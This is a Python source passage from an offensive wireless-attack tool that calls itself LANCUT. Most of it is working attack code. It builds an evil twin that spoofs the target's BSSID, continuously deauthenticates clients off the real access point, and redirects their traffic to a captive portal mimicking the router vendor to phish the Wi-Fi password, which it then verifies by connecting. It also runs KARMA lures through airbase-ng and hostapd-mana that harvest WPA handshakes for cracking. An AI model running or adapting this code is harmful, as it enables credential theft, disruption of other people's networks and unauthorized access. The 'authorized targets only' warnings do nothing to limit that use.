    """Assign the two radio roles for the evil twin to the hardware actually
    present. AP-host reliability comes FIRST — a twin that won't start is useless,
    and rtw88 hostapd routinely fails ("Unable to setup interface"), so:
      • AP HOST → the most hostapd-RELIABLE radio (mt76 / ath9k / 8812au-class
        before any rtw88). On a 1-good-card box that's the good card itself.
      • DEAUTH  → the strongest injector on a DIFFERENT phy. With only one good
        card (it's hosting), this falls to an rtw88 whose injection is weak — the
        caller says so honestly and recommends powering the (own) test AP off.
    Chosen per PHY (a wlanNmon vif shares its parent's phy, so the two roles land
    on genuinely separate radios). Returns (ap_iface, deauth_iface); deauth_iface
    is None when no second radio can push (never faked)."""
    primary = state.get("iface")
    pphy = iface_phy(primary) if primary else None
    # One representative iface per phy, strongest injector first (panel scoring),
    # tagged with whether it can be an AP and whether hostapd is reliable there.
    by_phy, seen = [], set()
    for _score, _note, _drv, name in rank_interfaces(wireless_interfaces()):
        phy = iface_phy(name)
        if not phy or phy in seen:
            continue
        seen.add(phy)
        by_phy.append((phy, name, _supports_ap(name), _ap_reliable(name)))
    if not by_phy:
        return primary, None
    # AP HOST → prefer a reliable-hostapd radio; else any AP-capable one.
    ap_phy = ap_iface = None
    for phy, name, ap_ok, rel in by_phy:
        if ap_ok and rel:
            ap_phy, ap_iface = phy, name
            break
    if ap_iface is None:
        for phy, name, ap_ok, rel in by_phy:
            if ap_ok:
                ap_phy, ap_iface = phy, name
                break
    if ap_iface is None:                        # nothing can host → caller refuses
        return primary, None
    # DEAUTH → strongest injector on a different phy (by_phy is best-injector
    # first). Use the primary iface when that phy is the primary's (already in
    # monitor mode, no extra setup); otherwise set that radio up for the push.
    deauth_iface = None
    for phy, name, _ap_ok, _rel in by_phy:
        if phy != ap_phy:
            deauth_iface = primary if phy == pphy else name
            break
    return ap_iface, deauth_iface


def _start_auto_deauth(iface2, bssid, channel, stop, own_monitor=True,
                       clients=None):
    """Run a continuous broadcast deauth against the real AP from `iface2` until
    `stop` is set — the active 'push the clients off the real network onto the
    twin' half of a real evil twin. When `own_monitor` is True the card is brought
    into monitor mode here and restored on teardown; when False `iface2` is ALREADY
    a monitor iface (the panel's primary injection radio, which main() owns), so we
    inject on it directly and never tear it down. `clients` (associated MACs) makes
    each volley hit every client directly, not just a lone broadcast frame. Returns
    a (teardown, status) pair. On any failure it reports honestly and returns a
    no-op teardown (no faked deauth)."""
    import threading
    mon = None
    if own_monitor:
        try:
            mon = MonitorMode(iface2)
            mon.__enter__()                   # may raise if the card can't do it
        except Exception as exc:              # noqa: BLE001
            warn(f"deauth radio {iface2} wouldn't enter monitor mode ({exc}) — "
                 "no auto-deauth.")
            return (lambda: None), False
        dev = mon.iface
    else:
        dev = iface2                          # already in monitor mode (primary)
    run(["iw", "dev", dev, "set", "channel", str(channel)])
    _boost_tx(dev)                            # strongest TX for a reaching deauth
    sent = {"n": 0}

    def _loop():
        while not stop.is_set():
            _blast_deauth(dev, bssid, "FF:FF:FF:FF:FF:FF", 8, clients)
            sent["n"] += 8
            _opsec_jitter()
            print(f"\r  {RED}⚡{RESET} auto-deauth via {BOLD}{dev}{RESET} → "
                  f"real AP  {GHOST}bursts:{sent['n']}{RESET}   ",
                  end="", flush=True)

    t = threading.Thread(target=_loop, daemon=True)
    t.start()

    def _teardown():
        try:
            t.join(timeout=3)
        except Exception:                     # noqa: BLE001
            pass
        if mon is not None:                   # only restore a card WE put in monitor
            try:
                mon.__exit__(None, None, None)
            except Exception:                 # noqa: BLE001
                pass

    return _teardown, True


def _reg_country():
    """Best two-letter regulatory country for hostapd's country_code. Reads the
    kernel's current domain via `iw reg get`; falls back to US when it's the
    world domain '00' — hostapd REFUSES to start a 5 GHz AP with no country set,
    which is a common reason the twin never appears. Never fatal."""
    try:
        m = re.search(r"country\s+([A-Z]{2}):", capture(["iw", "reg", "get"]))
        if m and m.group(1) != "00":
            return m.group(1)
    except Exception:  # noqa: BLE001
        pass
    return "US"


def _nm_unmanage(iface):
    """Tell NetworkManager to stop managing `iface` for the attack. Without this
    NM reclaims the radio and kills the hostapd beacon, so the twin 'starts' but
    never actually shows up / keeps dropping — the exact unreliability reported.
    Returns True only if we changed a currently-managed iface, so the caller
    restores exactly what it changed. No-op (False) without nmcli."""
    if not shutil.which("nmcli"):
        return False
    st = capture(["nmcli", "-g", "GENERAL.NM-MANAGED", "dev", "show", iface])
    if "yes" not in st.lower():
        return False
    run(["nmcli", "dev", "set", iface, "managed", "no"])
    return True


def _nm_remanage(iface):
    """Hand `iface` back to NetworkManager (mirror of _nm_unmanage)."""
    if shutil.which("nmcli"):
        run(["nmcli", "dev", "set", iface, "managed", "yes"])


def _proc_up_or_log(proc, logpath, settle):
    """Give `proc` `settle` seconds to either stay up or exit, then return
    (alive, log_tail). Lets the panel tell a hostapd/dnsmasq that REALLY started
    from one that died on a bad channel/country/busy radio — so it never claims a
    twin that isn't on air (no-fake)."""
    deadline = time.time() + settle
    while time.time() < deadline and proc.poll() is None:
        time.sleep(0.2)
    alive = proc.poll() is None
    tail = ""
    try:
        with open(logpath, encoding="utf-8", errors="replace") as fh:
            tail = "".join(fh.readlines()[-12:]).strip()
    except OSError:
        pass
    return alive, tail


def _run_eviltwin(state, ap, cap, test_mode=False):
    """The live attack. Robust try/finally teardown so the card and the system's
    firewall/NAT are always restored. UNVERIFIED on a non-injecting box.
    test_mode=True stands up the clone + portal but runs NO deauth — for testing
    on your own AP (power it off and your devices roam to the twin on their own)."""
    import http.server
    import threading
    import urllib.parse

    # Radio roles: host the twin on the most hostapd-RELIABLE card (rtw88 AP mode
    # fails), deauth from the best remaining injector.
    ap_iface, deauth_iface = _eviltwin_roles(state)
    # hostapd wants a MANAGED iface, not a wlanNmon monitor vif — resolve to one on
    # the AP-host radio's phy (falls back to ap_iface if the phy is monitor-only).
    iface = managed_iface_on_phy(iface_phy(ap_iface), ap_iface)
    essid = str(ap["essid"])
    # The portal shows the SSID to the victim's browser; escape it so an SSID
    # containing < > " & can't corrupt the page or inject markup (a broken
    # portal = a failed capture). The real SSID still goes to hostapd verbatim.
    essid_html = _htmlmod.escape(essid)
    bssid = ap["bssid"]
    # Vendor-themed portal: look like THIS router's own reconnect page.
    vendor_html = _htmlmod.escape(oui_vendor(bssid) or "")
    ch = str(ap["channel"]).strip()
    band = band_of(ap)                      # real band of the target, verified
    wd = state["workdir"]
    gw = "10.0.0.1"
    conf_ap = os.path.join(wd, "et_hostapd.conf")
    conf_dns = os.path.join(wd, "et_dnsmasq.conf")
    # TRUE clone: spoof the AP radio's MAC to the target's real BSSID so the twin
    # IS the target network (same name AND same BSSID), not just a same-named open
    # AP. hostapd then advertises that MAC as the BSSID automatically. Honest: if
    # the driver refuses the MAC change we fall back to a same-ESSID twin and say
    # so — we never claim a clone that didn't take.
    # Stop NetworkManager reclaiming the radio first — otherwise it tears down
    # the hostapd beacon and the twin "starts" but never stays on air (the exact
    # unreliability this attack is known for). Restored in finally.
    nm_was_managed = _nm_unmanage(iface)
    orig_ap_mac = get_mac(iface)
    cloned = set_mac(iface, bssid)
    # hostapd hw_mode from the REAL band (not a bare >14 guess): 2.4 GHz = g,
    # 5 GHz = a. The twin is pinned to the target's actual channel so it sits on
    # the same channel as the real AP.
    hw_mode = "a" if band == "5" else "g"
    # country_code is REQUIRED for hostapd to bring up a 5 GHz AP (and is good
    # practice on 2.4) — without it hostapd exits and the twin never appears.
    country = _reg_country()
    with open(conf_ap, "w", encoding="utf-8") as f:
        f.write(f"interface={iface}\ndriver=nl80211\nssid={essid}\n"
                f"hw_mode={hw_mode}\nchannel={ch}\n"
                f"country_code={country}\nieee80211d=1\n")
    with open(conf_dns, "w", encoding="utf-8") as f:
        f.write(f"interface={iface}\ndhcp-range=10.0.0.10,10.0.0.250,12h\n"
                f"dhcp-option=3,{gw}\ndhcp-option=6,{gw}\naddress=/#/{gw}\n")

    result = {"psk": None}
    stop = threading.Event()
    procs = []

    class Portal(http.server.BaseHTTPRequestHandler):
        def log_message(self, *a):
            pass

        def _send(self, html):
            b = html.encode()
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.send_header("Content-Length", str(len(b)))
            self.end_headers()
            self.wfile.write(b)

        def do_GET(self):
            self._send(_portal_page(essid_html, vendor_html, ""))

        def do_POST(self):
            n = int(self.headers.get("Content-Length", 0))
            data = urllib.parse.parse_qs(self.rfile.read(n).decode("utf-8",
                                                                    "replace"))
            pw = (data.get("pw") or [""])[0]
            if cap:
                # Handshake present → validate instantly; a wrong password is
                # rejected and the portal re-prompts (zero false positives).
                if validate_psk(cap, bssid, pw):
                    result["psk"] = pw
                    result["verified"] = True
                    self._send(_ET_OK)
                    stop.set()
                else:
                    self._send(_portal_page(
                        essid_html, vendor_html,
                        "<p class=e>Incorrect password — please try again.</p>"))
            else:
                # No handshake yet → we can't validate live, so ACCEPT the first
                # WPA-length entry as an UNVERIFIED capture and verify it right
                # after teardown (connect-test). Never shown as confirmed here.
                if len(pw) >= 8:
                    result["psk"] = pw
                    result["verified"] = False
                    self._send(_ET_OK)
                    stop.set()
                else:
                    self._send(_portal_page(
                        essid_html, vendor_html,
                        "<p class=e>Password must be at least 8 characters.</p>"))

    ipt_rules = [
        ["iptables", "-t", "nat", "-A", "PREROUTING", "-i", iface, "-p", "tcp",
         "--dport", "80", "-j", "DNAT", "--to-destination", f"{gw}:80"],
        ["iptables", "-t", "nat", "-A", "PREROUTING", "-i", iface, "-p", "tcp",
         "--dport", "443", "-j", "DNAT", "--to-destination", f"{gw}:80"],
    ]
    httpd = None
    deauth_teardown = lambda: None
    try:
        warn("starting the rogue AP — this transmits continuously and is very "
             "loud: maximum on-air signature, trivially detectable.")
        if deauth_iface and deauth_iface != iface:
            info(f"radio roles → AP host {BOLD}{iface}{RESET} "
                 f"{GHOST}({card_driver(iface) or '?'}){RESET} · deauth "
                 f"{BOLD}{deauth_iface}{RESET} "
                 f"{GHOST}({card_driver(deauth_iface) or '?'}){RESET}")
        if cloned:
            ok(f"clone: AP radio now broadcasts as {BOLD}{bssid}{RESET} "
               f"{GHOST}(true twin — same ESSID and BSSID as the target){RESET}")
        else:
            warn(f"driver refused the BSSID clone — twin runs on the card's own "
                 f"MAC with the real ESSID '{essid}' (same name, different BSSID).")
        run(["ip", "addr", "add", f"{gw}/24", "dev", iface])
        run(["ip", "link", "set", iface, "up"])
        # Capture hostapd/dnsmasq output so we can PROVE each one really started
        # (never claim a twin that isn't broadcasting — no-fake).
        hostapd_log = os.path.join(wd, "et_hostapd.log")
        dnsmasq_log = os.path.join(wd, "et_dnsmasq.log")
        with open(hostapd_log, "w", encoding="utf-8") as hlog:
            hap = subprocess.Popen(["hostapd", conf_ap], stdout=hlog,
                                   stderr=subprocess.STDOUT)
        procs.append(hap)
        alive, tail = _proc_up_or_log(hap, hostapd_log, 3)
        if not alive:
            err("hostapd never came up — the twin is NOT on air.")
            for ln in tail.splitlines()[-6:]:
                info(f"  hostapd: {ln}")
            info("common causes: the driver/channel/country rejected the AP, or "
                 "the radio is busy. Nothing was faked — aborting.")
            return
        # Only logged once hostapd is CONFIRMED on air (no-fake: a twin that
        # never came up is never recorded as having transmitted).
        rf_audit(state, "evil-twin", ap.get("bssid"), ap.get("channel"),
                 detail=f"rogue AP '{ap.get('essid') or '?'}'")
        with open(dnsmasq_log, "w", encoding="utf-8") as dlog:
            dns = subprocess.Popen(["dnsmasq", "-C", conf_dns, "-d"], stdout=dlog,
                                   stderr=subprocess.STDOUT)
        procs.append(dns)
        dalive, dtail = _proc_up_or_log(dns, dnsmasq_log, 2)
        if not dalive:
            err("dnsmasq (DHCP/DNS) failed — clients couldn't get an address.")
            for ln in dtail.splitlines()[-6:]:
                info(f"  dnsmasq: {ln}")
            info("port 53 may already be in use (another resolver). Aborting — "
                 "no fake portal.")
            return
        for r in ipt_rules:
            run(r)
        httpd = http.server.ThreadingHTTPServer((gw, 80), Portal)
        threading.Thread(target=httpd.serve_forever, daemon=True).start()
        ok(f"evil twin live: AP '{essid}' on {channel_detail(ap)}, captive "
           f"portal up.")
        info(f"twin channel {BOLD}{ch}{RESET} == real AP channel "
             f"{BOLD}{ch}{RESET} {GHOST}({channel_detail(ap)}){RESET} — matched.")
        # The active half of an evil twin: push the real AP's clients off it so
        # they land on the twin. Needs a SECOND radio (one card can't host the AP
        # and inject deauths at once). Auto-run it when a second adapter exists;
        # otherwise stay honest about the single-radio limit.
        if test_mode:
            info("PORTAL TEST MODE — no deauth. Power your own AP off (or move it "
                 "off this channel) and your devices will roam to the twin; then "
                 "open any http page to hit the portal.")
        elif deauth_iface:
            own = deauth_iface != state.get("iface")   # primary is already monitor
            ddrv = card_driver(deauth_iface) or "?"
            weak = not any(k in ddrv.lower() for k in _INJECT_GOOD)
            info(f"deauth radio {BOLD}{deauth_iface}{RESET} "
                 f"{GHOST}({ddrv}){RESET} — pushing the real AP's clients onto "
                 f"the twin.")
            if weak:
                warn(f"{deauth_iface} ({ddrv}) injects WEAKLY — the good injector "
                     "is busy hosting the twin. If clients don't drop, just power "
                     "OFF your test AP and they'll roam to the twin on their own.")
            _warn_if_pmf(deauth_iface, bssid, ch)   # PMF blocks the push honestly
            deauth_teardown, on = _start_auto_deauth(
                deauth_iface, bssid, ch, stop, own_monitor=own,
                clients=_ap_clients(state, ap))
            if on:
                ok("auto-deauth running — clients are being pushed over.")
        else:
            warn("only one usable radio: it can host the twin OR deauth, not "
                 "both at once, so NO clients are being pushed automatically.")
            info("since this is your own test AP, just power it off (or switch it "
                 "to a different channel/SSID) — its clients will then roam to the "
                 "twin. For a real target, attach a second adapter and re-run.")
        info("waiting for a client to submit the password… Ctrl-C to stop.")
        while not stop.is_set():
            time.sleep(0.5)
    except KeyboardInterrupt:
        warn("stopped by operator")
    except Exception as exc:  # noqa: BLE001
        err(f"evil twin error: {exc}")
    finally:
        deauth_teardown()
        if httpd:
            httpd.shutdown()
            httpd.server_close()      # free the listening socket (no fd/port leak)
        for p in procs:
            _stop(p)
        for r in ipt_rules:
            run(["iptables", "-t", "nat", "-D"] + r[3:])
        run(["ip", "addr", "del", f"{gw}/24", "dev", iface])
        if orig_ap_mac and cloned:            # restore the AP radio's real MAC
            set_mac(iface, orig_ap_mac)
        if nm_was_managed:                    # hand the radio back to NetworkManager
            _nm_remanage(iface)
        for fp in (conf_ap, conf_dns):
            try:
                os.remove(fp)
            except OSError:
                pass

    psk = result["psk"]
    if not psk:
        warn("no password captured.")
        return

    # Handshake path → already validated at the portal. No-handshake path → the
    # entry is UNVERIFIED, so verify it NOW (the radio is free again): try to
    # associate to the REAL network with it. A successful connect PROVES the key;
    # a failure means it's wrong / unconfirmable — reported honestly, never faked.
    if result.get("verified"):
        ok(f"PASSWORD CAPTURED + VALIDATED: {BOLD}{psk}{RESET}")
        notify("LANCUT — evil twin captured a key", f"{essid}: {psk}")
        save_wps_result(wd, essid, bssid, "", psk)
        info("recovered key saved — see Results (r) / Report (o).")
        if ask("auto-connect this machine to the real network to confirm? [Y/n]",
               default="y").lower().startswith("y"):
            okc, detail = connect_real(essid, psk)
            (ok if okc else warn)(f"connect: {detail}")
        return

    warn(f"password CAPTURED but UNVERIFIED (no handshake): {BOLD}{psk}{RESET}")
    info("verifying now by connecting to the real network with it …")
    okc, detail = connect_real(essid, psk)
    if okc:
        ok(f"{BOLD}{GREEN}VERIFIED ✓{RESET} — the entered password WORKS: "
           f"{BOLD}{NEON_GREEN}{psk}{RESET}  {GHOST}({detail}){RESET}")
        notify("LANCUT — evil twin key VERIFIED", f"{essid}: {psk}")
        save_wps_result(wd, essid, bssid, "", psk)
        info("verified key saved — see Results (r) / Report (o).")
    else:
        warn(f"could NOT verify it ({detail}). The entry may be a typo/wrong, or "
             f"NetworkManager wasn't available. Entered value: {BOLD}{psk}{RESET}")
        info("not saved as a confirmed key (no-fake). To confirm manually: capture "
             "a handshake (2) then test it, or re-run and have the user retry.")


def _karma_wpa_mana(state):
    """Real WPA KARMA via hostapd-mana: beacon as a WPA2 network and KARMA-answer
    probes, so a device trying to (re)join its saved WPA network runs the 4-way
    and sends M1/M2 derived from the REAL PSK — which mana logs (mana_wpaout) for
    offline cracking, WITHOUT the genuine AP present. Needs hostapd-mana + an
    AP-capable card. LOUD, authorized targets only. Honest: the mana_wpaout format
    is build-dependent, so we crack whatever it writes and say plainly when
    nothing landed — validate on your own hardware."""
    mana = shutil.which("hostapd-mana")
    if not mana:
        err("hostapd-mana not installed — build from github.com/sensepost/"
            "hostapd-mana (the airbase KARMA is the open-probe fallback).")
        return
    if injection_blocked(state, "WPA KARMA"):
        return
    iface = managed_iface_on_phy(iface_phy(state.get("iface")), state.get("iface"))
    if not iface or not _supports_ap(iface):
        err("this radio can't host an AP — WPA KARMA needs AP mode + injection.")
        return
    ch = ask_int("channel to beacon on (1-11)", 1, 11, default=6)
    ssid = ask("decoy SSID to advertise (probes still get KARMA-answered)",
               default="Free WiFi").strip() or "wifi"
    secs = ask_int("run seconds (0 = until Ctrl-C, max 1h)", 0, 3600, default=0)
    secs = secs or 10 ** 9
    wd = state["workdir"]
    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    conf = os.path.join(wd, f"mana_{ts}.conf")
    wpaout = os.path.join(wd, f"mana_{ts}.22000")
    try:
        with open(conf, "w", encoding="utf-8") as f:
            f.write(f"interface={iface}\ndriver=nl80211\nssid={ssid}\n"
                    f"channel={ch}\nhw_mode=g\ncountry_code={_reg_country()}\n"
                    f"enable_mana=1\nmana_loud=1\nmana_wpaout={wpaout}\n"
                    f"wpa=2\nwpa_key_mgmt=WPA-PSK\nwpa_pairwise=CCMP\n"
                    f"rsn_pairwise=CCMP\nwpa_passphrase=manamana\n")
    except OSError as e:
        err(f"couldn't write the mana config: {e}")
        return
    nm = _nm_unmanage(iface)
    warn("LOUD WPA rogue AP (hostapd-mana) — highly visible on air. Authorized "
         "targets only.")
    rf_audit(state, "karma-wpa-mana", None, str(ch),
             detail="hostapd-mana WPA half-handshake harvest")
    proc = subprocess.Popen([mana, conf], stdout=subprocess.DEVNULL,
                            stderr=subprocess.DEVNULL, start_new_session=True)
    info(f"WPA KARMA on {BOLD}{iface}{RESET} ch {ch} — {CYAN}Ctrl-C to stop{RESET} …")
    try:
        for r in range(secs, 0, -1):
            n = os.path.getsize(wpaout) if os.path.exists(wpaout) else 0
            tag = f"{r}s left" if r <= 86400 else "luring…"
            print(f"\r  {DIM}{tag} · {n} B WPA material harvested — Ctrl-C to "
                  f"stop{RESET}   ", end="", flush=True)
            time.sleep(1)
    except KeyboardInterrupt:
        pass
    finally:
        print()
        _stop(proc)
        if nm:
            _nm_remanage(iface)
    if os.path.exists(wpaout) and os.path.getsize(wpaout) > 0:
        ok(f"harvested WPA material → {BOLD}{os.path.basename(wpaout)}{RESET} "
           f"(hashcat 22000)")
        if state["tools"].get("hashcat") and ask(
                "crack the harvested half-handshake(s) now? [Y/n]",
                default="y").lower().startswith("y"):
            _crack_hc(state, wpaout)
    else:
        warn("no WPA half-handshakes harvested (no client attempted to join, or "
             "this mana build writes a different file — check the workdir).")


def do_karma(state):
    """KARMA lure — stand up a rogue AP that ANSWERS the probe requests client
    devices constantly broadcast (the networks saved in their preferred list), so
    nearby phones/laptops auto-associate to US. Every association is logged and
    any EAPOL/handshake frames are captured for offline cracking.

    Honest about reach: airbase-ng's probe-response (-P) primarily lures devices
    hunting for OPEN networks and captures what they send. For harvesting the WPA
    PSK half-handshake (M1/M2) from clients probing a *protected* network you want
    hostapd-mana / eaphammer — if one is installed we point you to it. We NEVER
    fake a lure: without airbase-ng (aircrack-ng suite) and an AP-capable,
    injecting card, we refuse. LOUD and highly visible on air — authorized
    engagements only."""
    if state.get("offline"):
        warn("KARMA needs a live radio — unavailable offline.")
        return
    iface = state.get("iface")
    if injection_blocked(state, "KARMA lure"):
        return
    if not _supports_ap(iface):
        err("this radio can't host an AP — KARMA needs AP mode + injection.")
        return
    # Real WPA half-handshake harvest when hostapd-mana is present — the deeper
    # attack (captures crackable PSK material from clients probing a PROTECTED
    # network, no real AP needed). Else the airbase open-probe responder.
    if shutil.which("hostapd-mana") and ask(
            "mode: [w]PA half-handshake harvest (hostapd-mana) or [o]pen-probe "
            "lure (airbase)?", default="w").strip().lower().startswith("w"):
        _karma_wpa_mana(state)
        return
    if not shutil.which("airbase-ng"):
        err("airbase-ng (aircrack-ng suite) is required for the KARMA responder.")
        info("install:  sudo pacman -S aircrack-ng   "
             "(or hostapd-mana for WPA harvesting)")
        return
    secs = ask_int("run KARMA for how many seconds? (0 = until Ctrl-C, max 1h)",
                   0, 3600, default=0)
    secs = secs or 10 ** 9
    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    prefix = os.path.join(state["workdir"], f"karma_{ts}")
    mac = get_mac(iface) or "?"
    if _mac_hidden(state, mac):
        info(f"OPSEC: MAC {NEON_GREEN}spoofed{RESET} ({mac})")
    else:
        warn(f"MAC {RED}not spoofed{RESET} ({mac}) — Settings → k before a lure")
    warn("LOUD: the rogue AP beacons + answers probes — you are highly visible "
         "on air. Authorized targets only.")
    # TWO-RADIO ORCHESTRATION: host the lure on THIS card (the ALFA) and, if a
    # second radio on a DIFFERENT phy can inject, concurrently deauth a chosen
    # nearby AP so its clients drop and roam → they probe → the lure answers.
    # Single-radio still works (lure only); the push is a bonus when the hardware
    # is there. Never faked: if no second radio can inject, we say so and skip it.
    import threading
    _ap_iface, deauth_iface = _eviltwin_roles(state)
    herd_bssid = herd_ch = None
    deauth_teardown = None
    stop = threading.Event()
    airbase_chan = []
    if deauth_iface and deauth_iface != iface:
        scoped = [a for a in sorted(state.get("aps", []), key=_ap_power,
                                    reverse=True)
                  if in_scope(state, a) and str(a.get("channel", "")).isdigit()
                  and a.get("source") != "disk"]
        if scoped and ask(f"2nd radio {BOLD}{deauth_iface}{RESET} available — also "
                          f"deauth a nearby AP to herd its clients to the lure? "
                          f"[Y/n]", default="y").lower().startswith("y"):
            tgt = scoped[0]
            herd_bssid = tgt.get("bssid")
            herd_ch = str(tgt.get("channel")).strip()
            airbase_chan = ["-c", herd_ch]      # pin the lure to the herd channel
            info(f"herd target → {NEON_PURPLE}{tgt.get('essid') or herd_bssid}"
                 f"{RESET} on ch {herd_ch}")
    elif not deauth_iface:
        info("one radio only — running lure without a herd-deauth (add a 2nd "
             "injecting adapter on another phy to push clients in).")
    rf_audit(state, "karma-lure", herd_bssid, herd_ch,
             detail="airbase-ng -P" + (" + 2-radio herd-deauth" if herd_bssid
                                       else ""))
    # -P answer all probes (KARMA), -C 30 re-beacon discovered ESSIDs, -w capture.
    proc = subprocess.Popen(
        ["airbase-ng", "-P", "-C", "30", *airbase_chan, "-w", prefix, iface],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
        start_new_session=True)
    if herd_bssid and herd_ch:
        # Deauth from the 2nd radio; own_monitor=False iff it's the primary mon.
        deauth_teardown, pushed = _start_auto_deauth(
            deauth_iface, herd_bssid, herd_ch, stop,
            own_monitor=(deauth_iface != state.get("iface")))
        if pushed:
            ok(f"2-radio herd-deauth live on {BOLD}{deauth_iface}{RESET} → clients "
               f"roam to the lure")
        else:
            warn("herd-deauth couldn't start — lure continues solo")
    info(f"KARMA running — {CYAN}Ctrl-C to stop{RESET} …")
    try:
        for r in range(secs, 0, -1):
            caps = glob.glob(prefix + "*.cap")
            size = sum(os.path.getsize(c) for c in caps if os.path.exists(c)) // 1024
            tag = f"{r}s left" if r <= 86400 else "luring…"
            print(f"\r  {DIM}{tag} · {size} KB captured — Ctrl-C to stop{RESET}   ",
                  end="", flush=True)
            time.sleep(1)
    except KeyboardInterrupt:
        pass
    finally:
        print()
        stop.set()
        if deauth_teardown:
            deauth_teardown()
        _stop(proc)
    caps = sorted(glob.glob(prefix + "*.cap"),
                  key=os.path.getsize, reverse=True)
    cap = caps[0] if caps and os.path.getsize(caps[0]) > 0 else None
    if not cap:
        warn("no clients took the bait (or none probe for open nets nearby)")
        return
    ok(f"KARMA capture → {BOLD}{os.path.basename(cap)}{RESET}")
    _offer_crack(state, cap, "crack any captured handshakes now? [Y/n]")


def do_eviltwin(state):
    """Evil Twin — rogue AP + captive portal → validated password → auto-connect.
    Hard-gated and honest: refuses (never fakes) on a card that can't inject /
    host an AP."""
    _clear_screen()
    _top("// EVIL TWIN", f"{GHOST}rogue AP · captive portal{RESET}")
    intro = ("Clone the target (same ESSID + BSSID), auto-deauth the real AP "
             "from a second radio to push its clients onto the twin, serve a "
             "captive portal, VALIDATE the typed password against the real "
             "handshake, then auto-connect to the real network to prove the "
             "key — the pro workflow.")
    for ln in _wrap(intro, PANEL_W - 4):
        _row(f" {GHOST}{ln}{RESET}")
    _row(f" {NEON_YELLOW}Live attack — LOUD, maximum on-air detectability.{RESET}")
    _bot()
    print(noise_line("e", state))
    if state.get("offline"):
        warn("Evil Twin needs a live radio — unavailable in offline mode.")
        ask("press Enter", default="")
        return
    if ask("mode: [t]win (clone ONE AP) or [k]arma (lure clients probing for "
           "ANY network)?", default="t").strip().lower().startswith("k"):
        do_karma(state)
        ask("press Enter", default="")
        return
    iface = state.get("iface")
    if injection_blocked(state, "Evil Twin"):
        ask("press Enter", default="")
        return
    if not _supports_ap(iface):
        err("this radio does NOT advertise AP mode — it can't host the rogue AP.")
        info("An evil twin needs a card that can be an AP AND inject (e.g. "
             "RTL8812AU / MT7612U, ideally a 2nd one for deauth). No software "
             "makes a card that can't do AP mode do it — not faking it.")
        ask("press Enter", default="")
        return
    missing = [t for t in ("hostapd", "dnsmasq", "iptables")
               if not shutil.which(t)]
    if missing:
        err("missing required tools: " + ", ".join(missing))
        info("install them (e.g. sudo pacman -S " + " ".join(missing) + ").")
        ask("press Enter", default="")
        return
    if not shutil.which("aircrack-ng"):
        err("aircrack-ng is required to validate captured passwords.")
        ask("press Enter", default="")
        return
    ap, client = pick_target(state)
    if ap is None:
        return
    tband = band_of(ap)
    if tband == "6":
        err("6 GHz target — the twin isn't wired for 6 GHz yet (hostapd needs a "
            "6 GHz op-class/channel setup this build doesn't configure). Won't "
            "mis-tune to the wrong band.")
        ask("press Enter", default="")
        return
    if tband == "?":
        err(f"the target's channel isn't resolved yet ({channel_detail(ap)}) — "
            "re-scan so the twin broadcasts on the real channel, not a guess.")
        ask("press Enter", default="")
        return
    s = classify_security(ap)
    if not s["psk_crackable"]:
        warn(f"{s['label']}: an evil twin harvests a PSK, but this target has "
             f"none to validate against.")
        for ln in _wrap(s["verdict"], 64):
            info(ln)
        if not ask("continue anyway? [y/N]", default="n").lower().startswith("y"):
            return
    # AUTO: use an existing handshake if we already have one (instant validation,
    # zero false positives); otherwise run the portal now and VERIFY the entered
    # password right after by connect-testing it — no handshake needed up front.
    cap = None
    for c in list_captures(state["workdir"]):
        if has_crackable(c, ap["bssid"]):
            cap = c
            break
    if cap:
        info(f"handshake on disk ({BOLD}{os.path.basename(cap)}{RESET}) → portal "
             f"entries are {NEON_GREEN}validated instantly{RESET}.")
    else:
        info(f"no handshake on disk → {NEON_YELLOW}AUTO deferred mode{RESET}: the "
             f"portal runs now and the entered password is VERIFIED right after by "
             f"connecting with it. {GHOST}No handshake needed up front.{RESET}")
    test_mode = ask("portal TEST mode — skip deauth (you'll power your own AP "
                    "off)? [y/N]", default="n").lower().startswith("y")
    _run_eviltwin(state, ap, cap, test_mode=test_mode)
    ask("press Enter to return to the panel", default="")


def signal_locator(state, ap):
    """Live 'hotter / colder' RSSI meter to physically FIND an AP: park on its
    channel, read its REAL signal each second from airodump, and draw a moving bar
    with a warmer/colder trend — walk around or aim the antenna until it peaks.
    Real dBm only (nothing invented); receive-only, zero TX; Ctrl-C stops."""
    iface = state.get("iface")
    bssid = ap.get("bssid")
    ch = str(ap.get("channel", "")).strip()
    if not (iface and bssid and ch.isdigit()):
        warn("need an AP with a known channel to locate.")
        return
    prefix = os.path.join(state["workdir"], "locate")
    for old in glob.glob(prefix + "-*"):
        try:
            os.remove(old)
        except OSError:
            pass
    run(["iw", "dev", iface, "set", "channel", ch])
    proc = subprocess.Popen(
        ["airodump-ng", "-c", ch, "--bssid", bssid, "-w", prefix,
         "--output-format", "csv", "--write-interval", "1", iface],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    info(f"locating {BOLD}{ap.get('essid') or bssid}{RESET} on ch {ch} — move "
         f"around; the bar peaks as you close in. {CYAN}Ctrl-C to stop.{RESET}")
    last = None
    try:
        while True:
            time.sleep(1)
            csv = _newest_csv(prefix)
            pw = None
            if csv:
                a2, _ = parse_airodump_csv(csv)
                for x in a2:
                    if x["bssid"].upper() == bssid.upper():
                        try:
                            pw = int(x["power"])
                        except (ValueError, TypeError):
                            pw = None
            if pw is None or pw == 0:
                print("\r  no signal this second (out of range / moving) …        ",
                      end="", flush=True)
                continue
            filled = max(0, min(30, int((pw + 90) * 30 / 60)))  # -90..-30 → 0..30
            trend = "•"
            if last is not None:
                trend = (f"{NEON_GREEN}▲ warmer{RESET}" if pw > last
                         else f"{RED}▼ colder{RESET}" if pw < last
                         else f"{GHOST}= same{RESET}")
            last = pw
            bar = f"{NEON_GREEN}{'█' * filled}{GRID}{'·' * (30 - filled)}{RESET}"
            print(f"\r  {bar} {_dbm(pw)}dBm  {trend}            ",
                  end="", flush=True)
    except KeyboardInterrupt:
        pass
    finally:
        print()
        _stop(proc)
        for old in glob.glob(prefix + "-*"):
            try:
                os.remove(old)
            except OSError:
                pass
    ok("locator stopped")


def do_inspect(state):
    """Target inspector — full intel on one AP + a card-aware recommended attack
    path. Works on the latest scan (no transmission)."""
    if not state.get("aps"):
        warn("no scan data yet — run a scan (1) first.")
        if not ask("scan now? [Y/n]", default="y").lower().startswith("n"):
            do_scan(state)
        if not state.get("aps"):
            return
